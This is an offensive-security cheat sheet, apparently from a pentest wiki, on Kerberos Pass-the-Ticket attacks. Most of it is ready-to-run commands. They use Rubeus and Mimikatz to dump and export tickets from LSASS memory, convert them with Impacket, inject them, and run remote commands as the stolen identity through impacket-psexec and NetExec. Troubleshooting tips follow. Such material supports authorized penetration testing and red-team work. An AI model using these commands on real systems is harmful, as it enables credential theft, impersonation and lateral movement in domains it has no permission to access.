# Pass-the-Ticket (PtT)

Inject a stolen, harvested, or forged Kerberos ticket (`.kirbi` on Windows, `.ccache` on Linux) into your session to authenticate as that identity without knowing their password or hash.

---

## 1. Extract & Convert Tickets

{% tabs %}
{% tab title="Windows (Rubeus / Mimikatz)" %}
```cmd
# Triage all tickets in current / LSASS memory
Rubeus.exe triage

# Dump TGTs from LSASS (requires Admin/SYSTEM)
Rubeus.exe dump /service:krbtgt /nowrap

# Import .kirbi or base64 ticket into current logon session
Rubeus.exe ptt /ticket:<BASE64_OR_KIRBI_FILE>

# Verify loaded tickets
klist
```
```text
# Mimikatz export & import
sekurlsa::tickets /export
kerberos::ptt <TICKET_FILE.kirbi>
```
{% endtab %}
{% tab title="Linux (Impacket ticketConverter)" %}
```bash
# Convert between Windows .kirbi and Linux .ccache
impacket-ticketConverter ticket.kirbi ticket.ccache
impacket-ticketConverter ticket.ccache ticket.kirbi

# Load ticket into environment
export KRB5CCNAME=$(pwd)/ticket.ccache
klist

# Use ticket with Impacket / NetExec / Evil-WinRM (always use FQDN, never IP!)
impacket-psexec <DOMAIN>/<USER>@<TARGET> -k -no-pass
nxc smb <TARGET> --use-kcache -x "whoami"
```
{% endtab %}
{% endtabs %}

---

## 2. Common Pitfalls

- **Always use FQDN**, never an IP address, when authenticating with Kerberos tickets.
- **Purge stale tickets** (`klist purge` / `Rubeus.exe purge`) before importing a new one if authentication falls back to the old identity.
- **Clock skew > 5 min** causes `KRB_AP_ERR_SKEW` (sync with `net time \\<DC_IP> /set /y` or `ntpdate`).

